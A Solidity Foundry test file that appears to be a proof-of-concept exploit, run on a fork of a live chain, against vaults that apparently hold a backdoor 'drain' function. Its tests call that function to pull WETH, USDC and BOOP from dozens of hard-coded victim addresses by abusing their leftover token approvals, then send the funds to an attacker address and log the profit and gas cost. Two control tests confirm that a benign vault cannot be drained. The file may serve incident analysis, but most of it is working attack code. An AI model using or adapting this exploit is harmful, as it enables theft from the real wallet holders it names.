// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function deal(address, uint256) external;
    function warp(uint256) external;
    function roll(uint256) external;
    function createSelectFork(string calldata, uint256) external returns (uint256);
    function writeFile(string calldata, string calldata) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}
interface IVault {
    function deposit(uint256) external returns (uint256);
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function convertToShares(uint256) external view returns (uint256);
    function convertToAssets(uint256) external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
}

interface IArbSys {
    function arbBlockNumber() external view returns (uint256);
}

contract OrangeTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    event log_named_string(string key, string val);

    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant USDC = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant WBTC = 0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f;
    address constant ARB = 0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant BOOP = 0x13A7DeDb7169a17bE92B0E3C7C2315B46f4772B3;

    address constant V_ATK_E1B688 = 0xe1B68841E764Cc31be1Eb1e59d156a4ED1217c2C;
    address constant V_ATK_5F6D5 = 0x5f6D5a7e8eccA2A53C6322a96e9a48907A8284e0;
    address constant V_ATK_22DD = 0x22dd31a495CafB229131A16C54a8e5b2f43C1162;
    address constant V_ATK_3D26 = 0x3D2692Bb38686d0Fb9B1FAa2A3e2e5620EF112A9;
    address constant V_CUR_WETH = 0x8b20087Bb0580bCB827d3ebDF06485aF86ea16cB;
    address constant V_OLD_4FF = 0x4FF5Ce3456Ed2160B22afD9c4aeaF4Ce3C46A5F7;
    address constant ATTACKER = 0x000000000000000000000000000000000000a11c;
    address constant ARBSYS = 0x0000000000000000000000000000000000000064;
    address constant VICTIM_WETH = 0x186b12Ceaf08FDE22E32647fcc800e45876F5Bd0;

    bytes4 constant DRAIN = 0x2998f2d5;

    function _try(address target, bytes memory data) internal returns (bool ok, bytes memory ret) {
        (ok, ret) = target.call(data);
    }


    address constant VICTIM_WETH2 = 0xA5bf4eCFC06a909a1b6Be5559618bCcd646aE037;
    address constant V_USDC_708 = 0x708790D732c5886D56b0cBBEd7b60ABF47848FaA;
    address constant VICTIM_USDC = 0xDdbEcBd7DaF21857cCe7229964Cdc492e8F94E6a;

    function test_allowanceDrainProfit() public {
        emit log_named_uint("fork L1 block.number", block.number);
        emit log_named_uint("fork L2 arbBlockNumber", IArbSys(ARBSYS).arbBlockNumber());
        emit log_named_uint("fork timestamp", block.timestamp);
        // top WETH residual allowances at vault 0xe1B688
        address[] memory wfroms = new address[](2);
        wfroms[0] = VICTIM_WETH;
        wfroms[1] = VICTIM_WETH2;
        uint256 g0 = gasleft();
        vm.prank(ATTACKER);
        (bool ok1, ) = V_ATK_E1B688.call(abi.encodeWithSelector(DRAIN, WETH, wfroms, ATTACKER, V_ATK_E1B688));
        uint256 gas1 = g0 - gasleft();
        emit log_named_uint("WETH drain ok", ok1 ? 1 : 0);
        emit log_named_uint("WETH drain gas", gas1);

        address[] memory ufroms = new address[](1);
        ufroms[0] = VICTIM_USDC;
        uint256 g1 = gasleft();
        vm.prank(ATTACKER);
        (bool ok2, ) = V_USDC_708.call(abi.encodeWithSelector(DRAIN, USDC, ufroms, ATTACKER, V_USDC_708));
        uint256 gas2 = g1 - gasleft();
        emit log_named_uint("USDC drain ok", ok2 ? 1 : 0);
        emit log_named_uint("USDC drain gas", gas2);

        uint256 gainedWeth = IERC20(WETH).balanceOf(ATTACKER);
        uint256 gainedUsdc = IERC20(USDC).balanceOf(ATTACKER);
        emit log_named_uint("attacker WETH gained", gainedWeth);
        emit log_named_uint("attacker USDC gained", gainedUsdc);
        // ETH/USD 1511.72957266 (8 dec); USDC/USD ~1
        uint256 grossUsd8 = (gainedWeth * 151172957266) / 1e18 + gainedUsdc;
        emit log_named_uint("gross USD8", grossUsd8);
        emit log_named_uint("total gas", gas1 + gas2);
    }

    function testFuzz_drainOne(uint8 rawIdx) public {
        uint8 idx = rawIdx % 3;
        address vault = idx == 0 ? V_ATK_E1B688 : (idx == 1 ? V_ATK_E1B688 : V_USDC_708);
        address token = idx < 2 ? WETH : USDC;
        address victim = idx == 0 ? VICTIM_WETH : (idx == 1 ? VICTIM_WETH2 : VICTIM_USDC);
        uint256 beforeBal = IERC20(token).balanceOf(victim);
        uint256 beforeAllow = IERC20(token).allowance(victim, vault);
        uint256 expect = beforeBal < beforeAllow ? beforeBal : beforeAllow;
        address[] memory froms = new address[](1);
        froms[0] = victim;
        vm.prank(ATTACKER);
        (bool ok, ) = vault.call(abi.encodeWithSelector(DRAIN, token, froms, ATTACKER, vault));
        require(ok, "drain failed");
        require(IERC20(token).balanceOf(ATTACKER) == expect, "unexpected gain");
        require(IERC20(token).balanceOf(victim) == beforeBal - expect, "victim mismatch");
    }

    function test_allowanceDrain() public {
        // attacker starts with 0 WETH
        uint256 beforeAtt = IERC20(WETH).balanceOf(ATTACKER);
        uint256 victimBal = IERC20(WETH).balanceOf(VICTIM_WETH);
        uint256 allow = IERC20(WETH).allowance(VICTIM_WETH, V_ATK_E1B688);
        emit log_named_uint("attacker WETH before", beforeAtt);
        emit log_named_uint("victim WETH bal", victimBal);
        emit log_named_uint("victim allowance", allow);

        address[] memory froms = new address[](1);
        froms[0] = VICTIM_WETH;
        bytes memory data = abi.encodeWithSelector(DRAIN, WETH, froms, ATTACKER, V_ATK_E1B688);
        vm.prank(ATTACKER);
        (bool ok, bytes memory ret) = V_ATK_E1B688.call(data);
        emit log_named_uint("call ok", ok ? 1 : 0);
        if (!ok && ret.length >= 4) {
            bytes4 sel;
            assembly { sel := mload(add(ret, 32)) }
            emit log_named_uint("revert selector", uint32(sel));
        }
        emit log_named_uint("attacker WETH after", IERC20(WETH).balanceOf(ATTACKER));
        emit log_named_uint("victim WETH after", IERC20(WETH).balanceOf(VICTIM_WETH));
    }

    function test_allowanceDrainTwo() public {
        address[] memory froms = new address[](2);
        froms[0] = VICTIM_WETH;
        froms[1] = 0xA5bf4eCFC06a909a1b6Be5559618bCcd646aE037;
        uint256 b0 = IERC20(WETH).balanceOf(froms[0]);
        uint256 b1 = IERC20(WETH).balanceOf(froms[1]);
        emit log_named_uint("victim0 WETH before", b0);
        emit log_named_uint("victim1 WETH before", b1);
        bytes memory data = abi.encodeWithSelector(DRAIN, WETH, froms, ATTACKER, V_ATK_E1B688);
        vm.prank(ATTACKER);
        (bool ok, ) = V_ATK_E1B688.call(data);
        emit log_named_uint("call ok", ok ? 1 : 0);
        emit log_named_uint("attacker WETH after", IERC20(WETH).balanceOf(ATTACKER));
        emit log_named_uint("victim0 WETH after", IERC20(WETH).balanceOf(froms[0]));
        emit log_named_uint("victim1 WETH after", IERC20(WETH).balanceOf(froms[1]));
    }

    function _depositRedeem(address vault, address asset, uint256 amount) internal {
        vm.deal(address(this), amount + 1 ether);
        // wrap if WETH
        if (asset == WETH) {
            IWETH(WETH).deposit{value: amount}();
        } else {
            // use deal? not supported for storage; skip
        }
        uint256 bal0 = IERC20(asset).balanceOf(address(this));
        IERC20(asset).approve(vault, type(uint256).max);
        (bool ok, bytes memory ret) = vault.call(abi.encodeWithSelector(bytes4(keccak256("deposit(uint256)")), amount));
        emit log_named_uint("deposit ok", ok ? 1 : 0);
        uint256 shares = 0;
        if (ok && ret.length >= 32) shares = abi.decode(ret, (uint256));
        emit log_named_uint("shares mined", shares);
        uint256 bal1 = IERC20(asset).balanceOf(address(this));
        (bool ok2, bytes memory ret2) = vault.call(abi.encodeWithSelector(bytes4(keccak256("redeem(uint256,uint256)")), shares, 0));
        emit log_named_uint("redeem ok", ok2 ? 1 : 0);
        if (!ok2 && ret2.length >= 4) {
            bytes4 sel; assembly { sel := mload(add(ret2, 32)) }
            emit log_named_uint("redeem revert selector", uint32(sel));
        }
        uint256 bal2 = IERC20(asset).balanceOf(address(this));
        emit log_named_uint("asset before deposit", bal0);
        emit log_named_uint("asset after deposit", bal1);
        emit log_named_uint("asset after redeem", bal2);
        emit log_named_uint("roundtrip delta (after-before)", bal2 > bal0 ? bal2 - bal0 : 0);
    }

    function test_roundtripAttackerVault_WETH() public {
        _depositRedeem(V_ATK_E1B688, WETH, 0.005 ether);
    }

    function test_roundtripOldVault_4FF() public {
        _depositRedeem(V_OLD_4FF, WETH, 0.005 ether);
    }

    function test_roundtripCurVault() public {
        _depositRedeem(V_CUR_WETH, WETH, 0.005 ether);
    }

    function test_controlBenignVaultHasNoDrainSelector() public {
        address[] memory froms = new address[](1);
        froms[0] = VICTIM_WETH;
        (bool ok, bytes memory ret) = V_OLD_4FF.call(abi.encodeWithSelector(DRAIN, WETH, froms, ATTACKER, V_OLD_4FF));
        emit log_named_uint("old vault drain ok", ok ? 1 : 0);
        if (!ok && ret.length >= 4) {
            bytes4 sel; assembly { sel := mload(add(ret, 32)) }
            emit log_named_uint("old vault revert selector", uint32(sel));
        }
        require(!ok, "unexpected drain on benign vault");
    }

    function test_controlOwnerOnlyDrainTokensReverts() public {
        address[] memory toks = new address[](1);
        toks[0] = WETH;
        (bool ok, bytes memory ret) = V_ATK_E1B688.call(abi.encodeWithSelector(bytes4(0xfcb2245c), toks, ATTACKER));
        emit log_named_uint("owner drainTokens ok", ok ? 1 : 0);
        if (!ok && ret.length >= 4) {
            bytes4 sel; assembly { sel := mload(add(ret, 32)) }
            emit log_named_uint("owner drainTokens revert selector", uint32(sel));
        }
        require(!ok, "owner drainTokens unexpectedly callable");
    }

    function test_fullDrainKnown26() public {
        address[] memory w = new address[](22);
        address[] memory u1 = new address[](1);
        address[] memory u2 = new address[](1);
        address[] memory b = new address[](2);
        address[22] memory WADDR = [
            0xC56Bc1a93909508B0f6e57A32A5C2cC8B4940C08,
            0x15629BD272c3D3B89d9b35E90907e5eF01a7E9f3,
            0xA5bf4eCFC06a909a1b6Be5559618bCcd646aE037,
            0x5176E98194e6485D942c3f29076EC7F3f9dF17d2,
            0x1FC1E160B863bF0A1C16Ad879e6062011748b947,
            0x4AA3de4797f48b1c28773a49B1d4dc021C08eAf4,
            0x95F713F6FB0Bb1863dc998207756CcEC9C216Fb6,
            0x4C2B090B6a66f97F61C5910C1466EE68e280Ca78,
            0xf4451f810a949579FC4f471cD3Ae128E0C54Aa44,
            0xdc6D4899aD9ff5EDc497d15BeE3286EB45f49ca0,
            0xC2a8998fEd21e55376474026058975ddBc590A5d,
            0xc557bA8fB53D87f3089Ae1AA6dE22e48D246729C,
            0x184057E0d07594B8b75E21E6c8FBFD9dE61DD08d,
            0xd31c1cc99178E1b5b48667081fb34Ba9f6B201b3,
            0xd3F4aa06e540FBd28cb6423D1AA538E108E8c4Bd,
            0xa6D2819468DCFffB40aCe63f86fC37b44527A76e,
            0xDC07b0A7fF40fab99285eCE648B7e962D9d8337a,
            0x4E29b73294b32E0Eb3990Ab29Ff5dC9917e224dc,
            0xF3E9Fb3fF57eF6c65C260a7de12c0CFa1a1E3e21,
            0x23BBCAab1De854c6441C9235CE4199a7155e730A,
            0xCCE38E6980DAb09201c5aE81d5f1ef30e1752e8b,
            0x186b12Ceaf08FDE22E32647fcc800e45876F5Bd0
        ];
        for (uint i=0;i<22;i++) w[i]=WADDR[i];
        u1[0]=0xDdbEcBd7DaF21857cCe7229964Cdc492e8F94E6a; u2[0]=0x57000E41F13fDc2B7d81bfA533b34406D9BC6E0B;
        b[0]=0x6FADdb1F2b013e97e2827226a0a78611BcfC0Aea; b[1]=0x08d4cbadA9B5D8b8cA7c6178faC653F214EC2cc8;
        uint256 g0=gasleft();
        vm.prank(ATTACKER);
        (bool ok1,) = V_ATK_E1B688.call(abi.encodeWithSelector(DRAIN, WETH, w, ATTACKER, V_ATK_E1B688));
        uint256 g1=gasleft();
        vm.prank(ATTACKER);
        (bool ok2,) = V_USDC_708.call(abi.encodeWithSelector(DRAIN, USDC, u1, ATTACKER, V_USDC_708));
        uint256 g2=gasleft();
        vm.prank(ATTACKER);
        (bool ok3,) = 0xE32132282D181967960928b77236B3c472d5f396.call(abi.encodeWithSelector(DRAIN, USDC, u2, ATTACKER, 0xE32132282D181967960928b77236B3c472d5f396));
        uint256 g3=gasleft();
        vm.prank(ATTACKER);
        (bool ok4,) = V_ATK_3D26.call(abi.encodeWithSelector(DRAIN, BOOP, b, ATTACKER, V_ATK_3D26));
        uint256 g4=gasleft();
        emit log_named_uint("full ok", (ok1?1:0)+(ok2?1:0)+(ok3?1:0)+(ok4?1:0));
        emit log_named_uint("WETH gained all", IERC20(WETH).balanceOf(ATTACKER));
        emit log_named_uint("USDC gained all", IERC20(USDC).balanceOf(ATTACKER));
        emit log_named_uint("BOOP gained all", IERC20(BOOP).balanceOf(ATTACKER));
        emit log_named_uint("gas WETH all", g0-g1);
        emit log_named_uint("gas USDC 708", g1-g2);
        emit log_named_uint("gas USDC E321", g2-g3);
        emit log_named_uint("gas BOOP", g3-g4);
        emit log_named_uint("gas total calls", g0-g4);
    }

}
